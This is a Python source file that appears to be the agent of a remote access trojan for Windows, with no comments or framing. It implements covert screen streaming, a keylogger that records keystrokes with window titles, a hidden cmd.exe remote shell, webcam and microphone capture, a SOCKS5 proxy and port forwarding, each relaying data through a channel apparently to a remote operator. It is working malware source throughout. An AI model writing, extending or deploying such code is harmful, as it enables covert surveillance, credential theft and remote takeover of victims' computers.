import os, io, sys, json, time, base64, socket, select, threading, subprocess, tempfile

ST = {"stream": False, "keylog": False, "socks": None, "fwd": {}}

def screenshot_b64():
    from PIL import ImageGrab
    p = os.path.join(tempfile.gettempdir(), "sc.png")
    ImageGrab.grab().save(p, quality=70)
    d = base64.b64encode(open(p, "rb").read()).decode(); os.remove(p)
    return d

def _grab(w):
    try:
        import mss
        with mss.mss() as s:
            shot = s.grab(s.monitors[1])
            from PIL import Image
            img = Image.frombytes("RGB", shot.size, shot.rgb)
    except Exception:
        from PIL import ImageGrab
        img = ImageGrab.grab()
    if img.width > w:
        img = img.resize((w, int(img.height * w / img.width)))
    buf = io.BytesIO(); img.save(buf, "JPEG", quality=45)
    return base64.b64encode(buf.getvalue()).decode()

def _stream_loop(fps, w):
    import chan
    delay = 1.0 / max(1, fps)
    while ST["stream"]:
        try:
            chan.send({"t": "frame", "data": _grab(w)})
        except Exception:
            pass
        time.sleep(delay)

def stream_start(fps, w):
    if ST["stream"]: return "already"
    ST["stream"] = True
    threading.Thread(target=_stream_loop, args=(fps, w), daemon=True).start()
    return "started"

def stream_stop():
    ST["stream"] = False; return "stopped"

VK = {8: "[BKSP]", 9: "[TAB]", 13: "[ENTER]", 16: "[SHIFT]", 17: "[CTRL]", 18: "[ALT]",
      20: "[CAPS]", 27: "[ESC]", 32: " ", 46: "[DEL]", 37: "[LEFT]", 38: "[UP]",
      39: "[RIGHT]", 40: "[DOWN]"}
SPECIAL = {186: ";", 187: "=", 188: ",", 189: "-", 190: ".", 191: "/", 192: "`",
           219: "[", 220: "\\", 221: "]", 222: "'"}

def _win_title():
    try:
        import ctypes
        h = ctypes.windll.user32.GetForegroundWindow()
        n = ctypes.windll.user32.GetWindowTextLengthW(h)
        b = ctypes.create_unicode_buffer(n + 1)
        ctypes.windll.user32.GetWindowTextW(h, b, n + 1)
        return b.value
    except Exception:
        return ""

def _key_loop():
    import chan, ctypes
    buf, last_win, last_flush = [], "", time.time()
    while ST["keylog"]:
        try:
            win = _win_title()
            if win != last_win and buf:
                _flush(buf, last_win); buf, last_win = [], win
            last_win = win
            for code in range(8, 256):
                if ctypes.windll.user32.GetAsyncKeyState(code) & 0x0001:
                    if 65 <= code <= 90:
                        shift = ctypes.windll.user32.GetAsyncKeyState(16) & 0x8000
                        buf.append(chr(code) if shift else chr(code).lower())
                    elif 48 <= code <= 57:
                        buf.append(chr(code))
                    elif code in VK: buf.append(VK[code])
                    elif code in SPECIAL: buf.append(SPECIAL[code])
            if buf and time.time() - last_flush > 4:
                _flush(buf, last_win); buf = []; last_flush = time.time()
        except Exception:
            pass
        time.sleep(0.03)

def _flush(buf, win):
    try:
        import chan
        chan.send({"t": "keys", "window": win, "data": "".join(buf)})
    except Exception:
        pass

def keylog_start():
    if ST["keylog"]: return "already"
    ST["keylog"] = True
    threading.Thread(target=_key_loop, daemon=True).start()
    return "started"

def keylog_stop():
    ST["keylog"] = False; return "stopped"

def pty_open():
    ST["pty"] = subprocess.Popen("cmd.exe", stdin=subprocess.PIPE,
                                 stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                 bufsize=0, creationflags=0x08000000)
    def reader():
        import chan
        while ST.get("pty") and ST["pty"].poll() is None:
            try:
                chunk = ST["pty"].stdout.read(1)
                if chunk:
                    chan.send({"t": "pty", "data": chunk.decode("utf-8", "ignore")})
            except Exception:
                break
    threading.Thread(target=reader, daemon=True).start()
    return "ok"

def pty_write(data):
    p = ST.get("pty")
    if not p: return "no pty"
    p.stdin.write((data + "\r\n").encode()); p.stdin.flush()
    return "sent"

def pty_close():
    p = ST.get("pty")
    if p: p.kill()
    ST["pty"] = None
    return "closed"

def webcam():
    try:
        import cv2
        cam = cv2.VideoCapture(0, cv2.CAP_DSHOW)
        ok, frame = cam.read(); cam.release()
        if not ok: return "no cam"
        ok, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 70])
        return base64.b64encode(buf.tobytes()).decode()
    except Exception as e:
        return "ERR " + str(e)

def mic(secs=5):
    try:
        import sounddevice as sd, wave
        fs = 22050
        rec = sd.rec(int(secs * fs), samplerate=fs, channels=1, dtype="int16")
        sd.wait()
        p = os.path.join(tempfile.gettempdir(), "mic.wav")
        with wave.open(p, "wb") as w:
            w.setnchannels(1); w.setsampwidth(2); w.setframerate(fs)
            w.writeframes(rec.tobytes())
        d = base64.b64encode(open(p, "rb").read()).decode(); os.remove(p)
        return d
    except Exception as e:
        return "ERR " + str(e)

def _pipe(a, b):
    try:
        while True:
            r, _, _ = select.select([a, b], [], [], 60)
            if not r: break
            for s in r:
                d = s.recv(65536)
                if not d: return
                (b if s is a else a).sendall(d)
    except Exception:
        pass
    finally:
        for s in (a, b):
            try: s.close()
            except Exception: pass

def _socks_client(c):
    try:
        c.recv(262)
        c.sendall(b"\x05\x00")
        hdr = c.recv(4)
        if not hdr or hdr[1] != 1: return c.close()
        atyp = hdr[3]
        if atyp == 1: host = socket.inet_ntoa(c.recv(4))
        elif atyp == 3:
            ln = c.recv(1)[0]; host = c.recv(ln).decode()
        else:
            host = socket.inet_ntop(socket.AF_INET6, c.recv(16))
        port = int.from_bytes(c.recv(2), "big")
        r = socket.create_connection((host, port), timeout=10)
        c.sendall(b"\x05\x00\x00\x01" + socket.inet_aton("0.0.0.0") + b"\x00\x00")
        _pipe(c, r)
    except Exception:
        try: c.close()
        except Exception: pass

def socks_start(port=1080):
    if ST["socks"]: return "already"
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", port)); s.listen(32)
    ST["socks"] = s
    def acc():
        while ST["socks"]:
            try:
                c, _ = s.accept()
                threading.Thread(target=_socks_client, args=(c,), daemon=True).start()
            except Exception:
                break
    threading.Thread(target=acc, daemon=True).start()
    return "socks5 on 0.0.0.0:%d" % port

def socks_stop():
    s = ST["socks"]
    if s:
        try: s.close()
        except Exception: pass
    ST["socks"] = None
    return "stopped"

def forward(lport, rhost, rport):
    if lport in ST["fwd"]: return "already"
    s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", lport)); s.listen(16)
    ST["fwd"][lport] = s
    def acc():
        while lport in ST["fwd"]:
            try:
                c, _ = s.accept()
                r = socket.create_connection((rhost, rport), timeout=10)
                threading.Thread(target=_pipe, args=(c, r), daemon=True).start()
            except Exception:
                break
    threading.Thread(target=acc, daemon=True).start()
    return "0.0.0.0:%d -> %s:%d" % (lport, rhost, rport)

def forward_stop(lport):
    s = ST["fwd"].pop(lport, None)
    if s:
        try: s.close()
        except Exception: pass
    return "stopped"
